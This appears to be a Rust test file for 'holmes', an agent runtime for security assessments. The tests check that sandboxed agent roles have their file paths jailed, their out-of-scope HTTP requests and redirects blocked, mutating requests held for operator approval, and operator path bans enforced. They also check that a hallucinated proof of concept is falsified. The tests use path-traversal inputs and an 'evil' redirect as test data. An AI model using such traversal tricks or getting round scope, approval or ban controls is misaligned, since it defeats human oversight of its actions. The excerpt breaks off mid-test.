use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::time::Duration;

use holmes_kernel::{
    ActorRole, ApprovalDecision, BoundaryPolicy, CaseStore, ExecutionRecord, ExecutionStatus,
    Finding, FindingClass, FindingStatus, RiskActionClass, RiskTier, SandboxMode,
    SeverityCandidate, TargetSpec, VerificationOutcome, VerificationSpec, WEB_FETCH_TOOL,
    WEB_INTEL_FETCH_MEDIA_TYPE, WEB_INTEL_SEARCH_MEDIA_TYPE, WEB_SEARCH_TOOL, canonical_intel_url,
};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio::sync::broadcast;

use crate::web_fetch::{WebFetchRequest, html_to_markdown, normalize_intel_url};
use crate::web_intel::{IntelRoute, StructuredIntelQuery};
use crate::{
    ApprovalHub, HttpProbeRequest, RuntimeBroker, RuntimeError, RuntimeEvent, ShellExecRequest,
};

async fn spawn_mock_http_server() -> (String, tokio::task::JoinHandle<()>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first = req.lines().next().unwrap_or("");
                let (status, body) = if first.starts_with("GET /secret") {
                    ("200 OK", "LEAKED_TOKEN=holmes-canary-99")
                } else if first.starts_with("GET /control") {
                    ("200 OK", "public-homepage-ok")
                } else if first.starts_with("POST /mutate") {
                    ("200 OK", "MUTATION_APPLIED")
                } else {
                    ("404 Not Found", "not found")
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });
    (format!("http://{addr}"), handle)
}

fn setup_broker(
    dir: &std::path::Path,
    targets: Vec<TargetSpec>,
    policy: BoundaryPolicy,
) -> RuntimeBroker {
    let store = CaseStore::new(dir);
    store
        .open_case("case-rt", "runtime integration fixture", targets, policy)
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    RuntimeBroker::new(store, ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_secs(10))
}

#[tokio::test]
async fn local_sandbox_executes_captures_artifacts_enforces_timeout_and_jails_paths() {
    let temp = tempfile::tempdir().unwrap();
    let repo_dir = temp.path().join("sample-repo");
    fs::create_dir_all(repo_dir.join("src")).unwrap();
    fs::write(
        repo_dir.join("src/auth.rs"),
        "fn check_admin(role: &str) -> bool {\n    role == \"admin\" // vuln marker\n}\n",
    )
    .unwrap();

    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::RepoPath {
            id: "svc".into(),
            path: repo_dir.to_string_lossy().into_owned(),
            commit: Some("deadbeef".into()),
        }],
        BoundaryPolicy::default(),
    );

    // 1. Shell execution captures stdout into immutable BLAKE3 artifact.
    let res = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "echo HOLMES_SANDBOX_OK".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: Some("repo:svc".into()),
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(res.exit_code, Some(0));
    assert!(res.stdout_preview.contains("HOLMES_SANDBOX_OK"));
    let art = broker.store().read_artifact(&res.artifact_hash).unwrap();
    assert!(String::from_utf8_lossy(&art).contains("HOLMES_SANDBOX_OK"));

    // 2. Timeout terminates child process group cleanly.
    let timed = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "sleep 15".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 1,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert!(timed.timed_out);

    // 3. Path traversal out of workspace is rejected.
    assert!(
        broker
            .fs_write(ActorRole::Worker, "worker-1", "../escape.txt", b"x")
            .is_err()
    );

    // 4. White-box repo read & regex search work cleanly without any 16-file limit.
    let excerpt = broker
        .fs_read("repo:svc/src/auth.rs", Some(1), Some(3))
        .unwrap();
    assert!(excerpt.contains("2:     role == \"admin\""));
    let hits = broker
        .fs_search("vuln marker", Some("repo:svc"), 10)
        .unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].line, 2);

    // 5. Gen-4 tool crystallization writes executable helper + registers on ledger.
    let tool = broker
        .crystallize_tool(
            ActorRole::Worker,
            "worker-1",
            "tool-echo",
            "echo_helper",
            "Reusable helper script",
            Some("repo:svc".into()),
            "echo_helper.sh",
            b"#!/bin/sh\necho CRYSTALLIZED_TOOL_WORKS\n",
            "sh tools/echo_helper.sh",
        )
        .unwrap();
    assert_eq!(tool.entrypoint, "echo_helper.sh");
    let run_tool = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-2",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["tools/echo_helper.sh".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert!(run_tool.stdout_preview.contains("CRYSTALLIZED_TOOL_WORKS"));
}

#[tokio::test]
async fn live_risk_approval_hub_and_egress_proxy_enforce_scope_and_capture_traffic() {
    let (mock_origin, mock_task) = spawn_mock_http_server().await;
    let temp = tempfile::tempdir().unwrap();
    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::WebOrigin {
            origin: mock_origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );

    // 1. Out-of-scope HTTP request is immediately denied at runtime.
    let denied = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: "http://127.0.0.1:1/out-of-scope".into(),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await;
    assert!(denied.is_err());

    // 2. In-scope GET auto-succeeds and captures immutable traffic artifact.
    let get_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{mock_origin}/secret"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(get_resp.status, 200);
    assert!(get_resp.body_preview.contains("holmes-canary-99"));

    // 3. In-scope POST triggers live ApprovalHub -> pauses -> operator approves with pattern!
    let mut rx = broker.subscribe();
    let broker_bg = broker.clone();
    let post_url = format!("{mock_origin}/mutate");
    let post_url_bg = post_url.clone();
    let paused_task = tokio::spawn(async move {
        broker_bg
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "POST".into(),
                    url: post_url_bg,
                    headers: BTreeMap::new(),
                    body: Some("x=1".into()),
                    timeout_secs: Some(5),
                    intent_id: None,
                    session_slot: None,
                    follow_redirects: false,
                    auth_role: None,
                },
            )
            .await
    });

    // Wait for ApprovalPending event over live broadcast channel.
    let pending_req = loop {
        match rx.recv().await.unwrap() {
            RuntimeEvent::ApprovalPending { request, .. } => break request,
            _ => continue,
        }
    };
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .resolve_approval(
            rev,
            &pending_req.id,
            ApprovalDecision::ApprovedPattern {
                pattern: format!("POST {mock_origin}/mutate*"),
            },
            Some("allow mutation on lab endpoint".into()),
        )
        .unwrap();

    let post_resp = paused_task.await.unwrap().unwrap();
    assert_eq!(post_resp.status, 200);
    assert!(post_resp.body_preview.contains("MUTATION_APPLIED"));

    // Second matching POST now auto-succeeds without blocking!
    let post_resp2 = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{mock_origin}/mutate?again=1"),
                headers: BTreeMap::new(),
                body: Some("x=2".into()),
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(post_resp2.status, 200);

    // 4. Transparent EgressProxy captures in-scope HTTP and blocks out-of-scope with 403!
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let proxied_client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .build()
        .unwrap();
    let ok_via_proxy = proxied_client
        .get(format!("{mock_origin}/control"))
        .send()
        .await
        .unwrap();
    assert_eq!(ok_via_proxy.status().as_u16(), 200);
    assert_eq!(ok_via_proxy.text().await.unwrap(), "public-homepage-ok");

    let blocked_via_proxy = proxied_client
        .get("http://example.invalid/should-block")
        .send()
        .await
        .unwrap();
    assert_eq!(blocked_via_proxy.status().as_u16(), 403);

    mock_task.abort();
}

#[tokio::test]
async fn multi_domain_verification_runner_promotes_verified_and_falsifies_fake_findings() {
    let (mock_origin, mock_task) = spawn_mock_http_server().await;
    let temp = tempfile::tempdir().unwrap();
    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::WebOrigin {
            origin: mock_origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );

    let evidence = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{mock_origin}/secret"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await
        .unwrap();

    // 1. Valid HttpReplay finding with negative control -> Verifier promotes to Verified.
    broker
        .store()
        .propose_finding(
            ActorRole::Lead,
            "lead-1",
            Finding {
                id: "f-http-1".into(),
                title: "Unauthenticated secret token exposure".into(),
                class: FindingClass::SensitiveDataExposure,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-200".into()),
                target: mock_origin.clone(),
                summary: "/secret leaks holmes-canary-99 without auth".into(),
                impact: "Credential disclosure".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [evidence.artifact_hash.clone()].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{mock_origin}/secret"),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("holmes-canary-99".into()),
                    expect_header_contains: None,
                    negative_control_url: Some(format!("{mock_origin}/control")),
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: Some("holmes-canary-99".into()),
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "lead-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();

    let receipt = broker
        .run_verification("verifier-1", Some("independent-v1".into()), "f-http-1")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Verified);
    assert_eq!(
        broker.store().read_arc().unwrap().findings["f-http-1"].status,
        FindingStatus::Verified
    );

    // 2. Hallucinated CommandPoC finding -> Verifier falsifies & keeps Candidate.
    broker
        .store()
        .propose_finding(
            ActorRole::Lead,
            "lead-1",
            Finding {
                id: "f-fake-poc".into(),
                title: "Hallucinated command PoC".into(),
                class: FindingClass::RemoteCodeExecution,
                severity_candidate: SeverityCandidate::Critical,
                cwe: None,
                target: mock_origin.clone(),
                summary: "Claims script outputs PWNED".into(),
                impact: "RCE".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [evidence.artifact_hash].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "sh".into(),
                    args: vec!["-c".into(), "echo NOT_VULNERABLE".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("PWNED".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 10,
                },
                status: FindingStatus::Candidate,
                proposed_by: "lead-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();

    let fake_receipt = broker
        .run_verification("verifier-1", None, "f-fake-poc")
        .await
        .unwrap();
    assert_eq!(fake_receipt.outcome, VerificationOutcome::Falsified);
    assert_eq!(
        broker.store().read_arc().unwrap().findings["f-fake-poc"].status,
        FindingStatus::Candidate
    );

    mock_task.abort();
}

#[tokio::test]
async fn http_request_and_proxy_preserve_multiple_set_cookie_headers() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let _ = sock.read(&mut buf).await;
                let body = "{\"ok\":true}";
                let resp = format!(
                    "HTTP/1.1 200 OK\r\n\
                     Content-Type: application/json\r\n\
                     Set-Cookie: session_id=sess_12345; Path=/; HttpOnly\r\n\
                     Set-Cookie: csrf_token=csrf_99999; Path=/\r\n\
                     Content-Length: {}\r\n\
                     Connection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = sock.write_all(resp.as_bytes()).await;
                let _ = sock.shutdown().await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case"));
    let origin = format!("http://{addr}");
    store
        .open_case(
            "case-cookies",
            "Verify multiple Set-Cookie preservation",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            BoundaryPolicy::default(),
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    // 1. Direct `http_request` preserves BOTH Set-Cookie headers.
    let res = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/login"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(res.set_cookies.len(), 2);
    assert!(
        res.set_cookies
            .iter()
            .any(|c| c.contains("session_id=sess_12345"))
    );
    assert!(
        res.set_cookies
            .iter()
            .any(|c| c.contains("csrf_token=csrf_99999"))
    );

    // 2. Transparent EgressProxy also forwards BOTH Set-Cookie headers intact.
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .build()
        .unwrap();
    let proxied = client.get(format!("{origin}/login")).send().await.unwrap();
    let cookies: Vec<String> = proxied
        .headers()
        .get_all("set-cookie")
        .iter()
        .filter_map(|v| v.to_str().ok().map(ToOwned::to_owned))
        .collect();
    assert_eq!(cookies.len(), 2);
    assert!(cookies.iter().any(|c| c.contains("session_id=sess_12345")));
    assert!(cookies.iter().any(|c| c.contains("csrf_token=csrf_99999")));

    srv.abort();
}

#[tokio::test]
async fn sandbox_does_not_hang_on_background_child_stdio_and_fs_read_supports_artifacts() {
    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case-bg"));
    store
        .open_case(
            "case-bg",
            "Verify background child stdio non-blocking and artifact fs_read",
            vec![TargetSpec::HostPort {
                host: "127.0.0.1".into(),
                port: Some(8080),
                protocol: Some("tcp".into()),
            }],
            BoundaryPolicy::default(),
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    // 1. Backgrounded child inheriting stdout/stderr must NOT hang `shell_exec` past the short drain limit!
    let started = std::time::Instant::now();
    let shell_res = broker
        .exec_shell(
            ActorRole::Lead,
            "lead-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "echo BG_CHILD_CAPTURED; sleep 25 &".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    let elapsed = started.elapsed();
    assert_eq!(shell_res.exit_code, Some(0));
    assert!(!shell_res.timed_out);
    assert!(
        shell_res.stdout_preview.contains("BG_CHILD_CAPTURED"),
        "expected captured stdout before drain abort, got {:?}",
        shell_res.stdout_preview
    );
    assert!(
        elapsed < Duration::from_secs(7),
        "shell_exec hung waiting on backgrounded child pipe ({elapsed:?})"
    );

    // 2. `fs_read` resolves both `artifact:<hash>` and `artifacts/<hash>`, while rejecting path traversal!
    let hash = &shell_res.artifact_hash;
    let via_colon = broker
        .fs_read(&format!("artifact:{hash}"), Some(1), Some(50))
        .unwrap();
    assert!(via_colon.contains("BG_CHILD_CAPTURED"));
    let via_slash = broker
        .fs_read(&format!("artifacts/{hash}"), Some(1), Some(50))
        .unwrap();
    assert!(via_slash.contains("BG_CHILD_CAPTURED"));
    assert!(
        broker
            .fs_read("artifact:../events.jsonl", None, None)
            .is_err()
    );
}

#[tokio::test]
async fn minified_js_search_fs_append_redirect_scope_binary_and_proxy_chunked_host() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    // Mock server with: /redir-in (302 -> /landed), /redir-out (302 -> http://example.invalid/),
    // /bin (binary PNG bytes), /echo (returns received Host header + request body).
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://{addr}");
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                let header_end = loop {
                    let Ok(n) = sock.read(&mut tmp).await else {
                        return;
                    };
                    if n == 0 {
                        return;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break pos + 4;
                    }
                };
                let head = String::from_utf8_lossy(&buf[..header_end]).into_owned();
                let first_line = head.lines().next().unwrap_or("");
                let path = first_line.split_whitespace().nth(1).unwrap_or("/");
                let content_len: usize = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse().ok())
                            .flatten()
                    })
                    .unwrap_or(0);
                while buf.len() - header_end < content_len {
                    let Ok(n) = sock.read(&mut tmp).await else {
                        break;
                    };
                    if n == 0 {
                        break;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                }
                let body = String::from_utf8_lossy(&buf[header_end..]).into_owned();
                let host_hdr = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("host").then(|| v.trim().to_string())
                    })
                    .unwrap_or_default();

                if path == "/redir-in" {
                    let resp = "HTTP/1.1 302 Found\r\nLocation: /landed\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/landed" {
                    let resp = "HTTP/1.1 200 OK\r\nContent-Length: 9\r\nConnection: close\r\n\r\nLANDED_OK";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/redir-out" {
                    let resp = "HTTP/1.1 302 Found\r\nLocation: http://example.invalid/evil\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/bin" {
                    let mut resp = b"HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: 8\r\nConnection: close\r\n\r\n".to_vec();
                    resp.extend_from_slice(&[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x00]);
                    let _ = sock.write_all(&resp).await;
                } else {
                    let out = format!("host={host_hdr}|body={body}");
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{out}",
                        out.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                }
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let mut policy = BoundaryPolicy::default();
    policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, holmes_kernel::RiskTier::Auto);
    let broker = setup_broker(
        &temp.path().join("case-r2"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        policy,
    );

    // 1. Single-line minified JS bundle: match at byte 150,000 is centered cleanly (not clipped to byte 0..240)!
    let mut bundle = "var _wp=".to_string();
    bundle.push_str(&"a".repeat(150_000));
    bundle.push_str("fetch('/api/admin/secret_export',{method:'POST'});");
    bundle.push_str(&"b".repeat(20_000));
    broker
        .fs_write(ActorRole::Lead, "lead-1", "app.min.js", bundle.as_bytes())
        .unwrap();
    let hits = broker.fs_search("/api/admin/", None, 10).unwrap();
    assert_eq!(hits.len(), 1);
    assert!(
        hits[0].text.contains("/api/admin/secret_export"),
        "expected match-centered snippet, got {:?}",
        hits[0].text
    );

    // 2. Concurrent-safe `fs_append` preserves both entries without clobbering.
    broker
        .fs_append(ActorRole::Worker, "worker-1", "RECON_STATE.md", b"cookie=A")
        .unwrap();
    broker
        .fs_append(ActorRole::Worker, "worker-2", "RECON_STATE.md", b"cookie=B")
        .unwrap();
    let recon = broker.fs_read("RECON_STATE.md", None, None).unwrap();
    assert!(recon.contains("cookie=A") && recon.contains("cookie=B"));

    // 3. `http_request` follows in-scope redirects, blocks out-of-scope redirect hops, and flags binary!
    let landed = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/redir-in"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: true,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(landed.status, 200);
    assert_eq!(landed.body_preview, "LANDED_OK");
    assert!(
        landed
            .final_url
            .as_deref()
            .is_some_and(|u| u.ends_with("/landed"))
    );

    let stopped_oob = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/redir-out"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: true,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(stopped_oob.status, 302);
    assert_eq!(
        stopped_oob.redirect_location.as_deref(),
        Some("http://example.invalid/evil")
    );

    let bin_resp = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/bin"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
            },
        )
        .await
        .unwrap();
    assert!(bin_resp.is_binary);
    assert!(bin_resp.body_preview.contains("[BINARY RESPONSE:"));

    // 4. EgressProxy decodes Transfer-Encoding: chunked POST AND forwards custom Host header!
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let proxy_addr = proxy_url.strip_prefix("http://").unwrap();
    let mut stream = tokio::net::TcpStream::connect(proxy_addr).await.unwrap();
    let raw_chunked = format!(
        "POST {origin}/echo HTTP/1.1\r\nHost: vhost.internal\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n6\r\n_world\r\n0\r\n\r\n"
    );
    stream.write_all(raw_chunked.as_bytes()).await.unwrap();
    let mut raw_resp = Vec::new();
    stream.read_to_end(&mut raw_resp).await.unwrap();
    let resp_str = String::from_utf8_lossy(&raw_resp);
    assert!(
        resp_str.contains("host=vhost.internal|body=hello_world"),
        "expected chunked body + custom Host preserved through proxy, got {resp_str}"
    );

    // 5. Large stdout (>2.5 MiB) does not kill child with SIGPIPE (exit 141)!
    let big = broker
        .exec_shell(
            ActorRole::Lead,
            "lead-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec![
                    "-c".into(),
                    "dd if=/dev/zero bs=65536 count=45 2>/dev/null | tr '\\0' 'X'".into(),
                ],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(big.exit_code, Some(0));
    assert!(!big.timed_out);

    srv.abort();
}

#[tokio::test]
async fn approval_hub_cancel_all_wakes_waiter_immediately_and_clears_ledger_pending() {
    let temp = tempfile::tempdir().unwrap();
    let broker = setup_broker(
        &temp.path().join("case-cancel-appr"),
        vec![TargetSpec::WebOrigin {
            origin: "http://127.0.0.1:9".into(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );

    let req = holmes_kernel::ApprovalRequest {
        id: "appr-stop-1".into(),
        execution_id: "exec-stop-1".into(),
        actor: ActorRole::Worker,
        actor_id: "worker-1".into(),
        action_class: RiskActionClass::NetworkWrite,
        target: Some("127.0.0.1".into()),
        pattern_key: "POST http://127.0.0.1:9/danger".into(),
        summary: "POST /danger".into(),
        details_artifact_hash: None,
        requested_at_ms: 1,
        status: holmes_kernel::ApprovalStatus::Pending,
        resolved_at_ms: None,
        operator_note: None,
    };

    let hub = broker.approvals().clone();
    let store = broker.store().clone();
    let events = broker.events().clone();
    let waiter = tokio::spawn(async move {
        hub.request_and_wait(&store, &events, req, Duration::from_secs(120))
            .await
    });

    // Wait until pending waiter registers, then cancel_all() and confirm immediate wakeup!
    for _ in 0..30 {
        if broker.approvals().active_waiters() == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(broker.approvals().active_waiters(), 1);
    let started = std::time::Instant::now();
    assert_eq!(broker.approvals().cancel_all(), 1);
    let res = waiter.await.unwrap();
    assert!(res.is_err());
    assert!(started.elapsed() < Duration::from_secs(2));
    assert_eq!(
        broker.store().read_arc().unwrap().pending_approvals_count(),
        0
    );
}

// ---------------------------------------------------------------------------
// Slice P4-S0-ENFORCE: operator bans bind where the packets leave
// ---------------------------------------------------------------------------

use std::sync::Arc;

/// Loopback echo that records each request's start-line and answers `200 ok`.
async fn spawn_ban_echo() -> (u16, Arc<std::sync::Mutex<Vec<String>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let seen_srv = Arc::clone(&seen);
    tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener.accept().await else {
                break;
            };
            let seen = Arc::clone(&seen_srv);
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                loop {
                    let n = match s.read(&mut tmp).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => n,
                    };
                    buf.extend_from_slice(&tmp[..n]);
                    if buf.windows(4).any(|w| w == b"\r\n\r\n") || buf.len() > 16384 {
                        break;
                    }
                }
                seen.lock().unwrap().push(
                    String::from_utf8_lossy(&buf)
                        .lines()
                        .next()
                        .unwrap_or("")
                        .to_string(),
                );
                let _ = s
                    .write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                    .await;
            });
        }
    });
    (port, seen)
}

fn ban_get(url: String) -> HttpProbeRequest {
    HttpProbeRequest {
        method: "GET".into(),
        url,
        ..Default::default()
    }
}

fn ban_rule(id: &str, path: &str) -> holmes_kernel::DenyRule {
    holmes_kernel::DenyRule {
        id: id.into(),
        label: path.into(),
        host: None,
        path_pattern: path.into(),
        reason: "operator: stop".into(),
        source: "api".into(),
        created_at_ms: 1,
        active: true,
    }
}

fn open_ban_case(dir: &std::path::Path, case_id: &str, port: u16) -> CaseStore {
    let store = CaseStore::new(dir);
    store
        .open_case(
            case_id,
            "obj",
            vec![TargetSpec::HostPort {
                host: "127.0.0.1".into(),
                port: Some(port),
                protocol: None,
            }],
            BoundaryPolicy::authorized_assessment_default(),
        )
        .unwrap();
    store
}

#[tokio::test]
async fn operator_bans_bind_every_actor_and_lifting_restores_access() {
    let temp = tempfile::tempdir().unwrap();
    let (port, seen) = spawn_ban_echo().await;
    let store = open_ban_case(&temp.path().join("case-bans"), "case-bans", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_millis(300));
    let base = format!("http://127.0.0.1:{port}");
    let banned = format!("{base}/sso/sendSms");

    // Before the ban the request reaches the target.
    broker
        .http_request(ActorRole::Worker, "worker-1", ban_get(banned.clone()))
        .await
        .unwrap();
    let before = seen.lock().unwrap().len();

    // The operator bans the path (typed with a different case and a trailing slash).
    let st = store.read_arc().unwrap();
    let st = store
        .add_deny_rule(
            st.revision,
            holmes_kernel::DenyRule {
                path_pattern: "/SSO/SendSms/".into(),
